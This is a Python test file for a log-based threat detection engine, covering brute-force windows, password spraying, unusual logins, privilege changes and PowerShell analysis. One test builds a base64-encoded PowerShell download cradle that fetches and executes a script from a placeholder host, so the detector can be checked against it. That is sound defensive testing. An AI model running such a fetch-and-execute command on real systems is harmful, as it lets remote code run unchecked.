"""Detection engine v2 tests: time windows, calibration, correlation, config."""

import base64

from src.config import DetectionConfig
from src.detection.rules import (
    ALL_RULES,
    detect_brute_force,
    detect_password_spraying,
    detect_privilege_escalation,
    detect_suspicious_powershell,
    detect_unusual_auth,
    run_all_rules,
    run_detections,
)


def _fail(ts, ip="1.2.3.4", user="victim"):
    return {"timestamp": ts, "source_ip": ip, "username": user,
            "event_type": "login_failed", "severity": "medium", "description": "bad password"}


def _success(ts, ip="1.2.3.4", user="victim"):
    return {"timestamp": ts, "source_ip": ip, "username": user,
            "event_type": "login_success", "severity": "info", "description": "ok"}


class TestTimeWindows:
    def test_failures_spread_beyond_window_do_not_alert(self):
        # 6 failures, one per hour: never 5 within a 10-minute window.
        events = [_fail(f"2026-12-13T{8 + i:02d}:00:00") for i in range(6)]
        assert detect_brute_force(events) == []

    def test_failures_within_window_alert(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(6)]
        alerts = detect_brute_force(events)
        assert len(alerts) == 1
        assert alerts[0]["rule_id"] == "SA-0001"

    def test_window_is_configurable(self):
        events = [_fail(f"2026-12-13T08:{i * 5:02d}:00") for i in range(6)]  # 25 min span
        assert detect_brute_force(events, cfg=DetectionConfig(brute_force_window_minutes=10)) == []
        assert len(detect_brute_force(events, cfg=DetectionConfig(brute_force_window_minutes=60))) == 1

    def test_threshold_is_configurable(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(4)]
        assert detect_brute_force(events, cfg=DetectionConfig(brute_force_threshold=5)) == []
        assert len(detect_brute_force(events, cfg=DetectionConfig(brute_force_threshold=3))) == 1

    def test_last_seen_is_actual_last_event(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(8)]
        alert = detect_brute_force(events)[0]
        assert alert["last_seen"] == "2026-12-13T08:07:00"
        assert alert["first_seen"] == "2026-12-13T08:00:00"

    def test_unparseable_timestamps_excluded_with_note(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(6)]
        events.append(_fail("not-a-timestamp"))
        alert = detect_brute_force(events)[0]
        assert any("unparseable" in e for e in alert["evidence"])


class TestPowerShellCalibration:
    def test_benign_substrings_do_not_match(self):
        # v1 matched 'bypass'/'hidden'/'start-process' as substrings and raised
        # a high alert on this innocent deployment text. v2 must not.
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.1",
                   "username": "devops", "event_type": "powershell_exec",
                   "description": "Deploy script: bypass the cache, copy hidden files, start-process notepad"}]
        assert detect_suspicious_powershell(events) == []

    def test_reindex_maintenance_not_flagged(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.1",
                   "username": "devops", "event_type": "powershell_exec",
                   "description": "Routine maintenance: reindex database tables"}]
        assert detect_suspicious_powershell(events) == []

    def test_encoded_download_cradle_decoded_and_critical(self):
        payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"
        encoded = base64.b64encode(payload.encode("utf-16-le")).decode()
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.1",
                   "username": "svc", "event_type": "powershell_exec",
                   "description": f"powershell -EncodedCommand {encoded}"}]
        alerts = detect_suspicious_powershell(events)
        assert len(alerts) == 1
        assert alerts[0]["severity"] == "critical"
        assert alerts[0]["confidence"] == "high"
        assert any("Decoded" in e for e in alerts[0]["evidence"])
        ids = {t["technique_id"] for t in alerts[0]["mitre"]}
        assert {"T1059.001", "T1027", "T1105"} <= ids

    def test_weak_indicators_only_medium(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.1",
                   "username": "admin", "event_type": "powershell_exec",
                   "description": "powershell -WindowStyle Hidden deploy.ps1"}]
        alerts = detect_suspicious_powershell(events)
        assert len(alerts) == 1
        assert alerts[0]["severity"] == "medium"

    def test_invalid_base64_does_not_crash(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "event_type": "powershell_exec",
                   "description": "powershell -EncodedCommand !!!!notbase64!!!!"}]
        # 'encodedcommand' indicator still matches; decoding fails gracefully.
        alerts = detect_suspicious_powershell(events)
        assert isinstance(alerts, list)


class TestAuthAnomalies:
    def test_success_after_failures_includes_failure_events(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(4)]
        events.append(_success("2026-12-13T08:05:00"))
        alerts = [a for a in detect_unusual_auth(events) if a["rule_id"] == "SA-0004"]
        assert len(alerts) == 1
        assert len(alerts[0]["event_ids"]) == 5  # 4 failures + success referenced

    def test_lockout_counts_as_failure(self):
        events = [_fail("2026-12-13T08:00:00"), _fail("2026-12-13T08:01:00")]
        events.append({"timestamp": "2026-12-13T08:02:00", "source_ip": "1.2.3.4",
                       "username": "victim", "event_type": "login_locked",
                       "description": "locked"})
        events.append(_success("2026-12-13T08:03:00"))
        alerts = [a for a in detect_unusual_auth(events) if a["rule_id"] == "SA-0004"]
        assert len(alerts) == 1

    def test_success_long_after_failures_no_alert(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(4)]
        events.append(_success("2026-12-13T15:00:00"))  # 7 hours later
        assert [a for a in detect_unusual_auth(events) if a["rule_id"] == "SA-0004"] == []

    def test_off_hours_login_detected(self):
        events = [_success("2026-12-13T02:30:00", user="night_ops")]
        alerts = [a for a in detect_unusual_auth(events) if a["rule_id"] == "SA-0006"]
        assert len(alerts) == 1
        assert alerts[0]["severity"] == "low"

    def test_off_hours_can_be_disabled(self):
        events = [_success("2026-12-13T02:30:00", user="night_ops")]
        cfg = DetectionConfig(off_hours_detection_enabled=False)
        assert [a for a in detect_unusual_auth(events, cfg) if a["rule_id"] == "SA-0006"] == []

    def test_multiple_ips_within_window(self):
        events = [_success(f"2026-12-13T08:0{i}:00", ip=f"10.0.0.{i}", user="roamer") for i in range(1, 4)]
        alerts = [a for a in detect_unusual_auth(events) if a["rule_id"] == "SA-0005"]
        assert len(alerts) == 1


class TestSpraying:
    def test_many_accounts_one_ip(self):
        events = []
        for u in ("alice", "bob", "carol"):
            events += [_fail(f"2026-12-13T09:0{i}:00", ip="9.9.9.9", user=u) for i in range(2)]
        alerts = detect_password_spraying(events)
        assert len(alerts) == 1
        assert alerts[0]["rule_id"] == "SA-0002"
        assert alerts[0]["mitre"][0]["technique_id"] == "T1110.003"

    def test_single_account_many_failures_is_not_spraying(self):
        events = [_fail(f"2026-12-13T09:0{i}:00", user="same") for i in range(6)]
        assert detect_password_spraying(events) == []


class TestPrivilegeAndAccounts:
    def test_admin_group_change_detected(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.5",
                   "username": "hr_admin", "event_type": "account_modified",
                   "description": "Added svc_deploy to Domain Admins group"}]
        alerts = detect_privilege_escalation(events)
        assert any(a["rule_id"] == "SA-0011" for a in alerts)

    def test_benign_account_change_not_flagged(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.5",
                   "username": "hr", "event_type": "account_modified",
                   "description": "Updated phone number in profile"}]
        assert detect_privilege_escalation(events) == []

    def test_privileged_account_created(self):
        events = [{"timestamp": "2026-12-13T10:00:00", "source_ip": "10.0.0.5",
                   "username": "admin1", "event_type": "account_created",
                   "description": "Created local account with Administrators privileges"}]
        alerts = detect_privilege_escalation(events)
        assert any(a["rule_id"] == "SA-0012" for a in alerts)


class TestEngine:
    def test_rule_error_is_logged_not_faked_as_alert(self, monkeypatch, caplog):
        def broken(events, cfg=None):
            raise RuntimeError("boom")
        monkeypatch.setattr("src.detection.rules.ALL_RULES", [broken])
        alerts = run_all_rules([])
        assert alerts == []  # no fake "Rule Error" alert
        assert "boom" in caplog.text or "failed" in caplog.text

    def test_db_ids_propagate_to_alerts(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(6)]
        events = [dict(e, _db_id=n) for n, e in enumerate(events, start=100)]
        alert = detect_brute_force(events)[0]
        assert alert["event_db_ids"] == list(range(100, 106))

    def test_run_detections_includes_sigma_and_reports_errors(self):
        alerts, errors = run_detections([], DetectionConfig())
        assert isinstance(alerts, list)
        assert isinstance(errors, list)

    def test_all_alerts_have_required_fields(self):
        events = [_fail(f"2026-12-13T08:{i:02d}:00") for i in range(6)]
        for alert in run_all_rules(events):
            for key in ("rule_id", "rule_name", "severity", "risk_score", "confidence",
                        "evidence", "description", "event_ids", "investigation_steps",
                        "mitre", "first_seen", "last_seen"):
                assert key in alert
            assert alert["confidence"] in ("low", "medium", "high")
            assert 0 <= alert["risk_score"] <= 100
            assert alert["event_ids"]  # every alert references real events

    def test_all_rules_accept_config_keyword(self):
        for rule in ALL_RULES:
            assert rule([], cfg=DetectionConfig()) == []
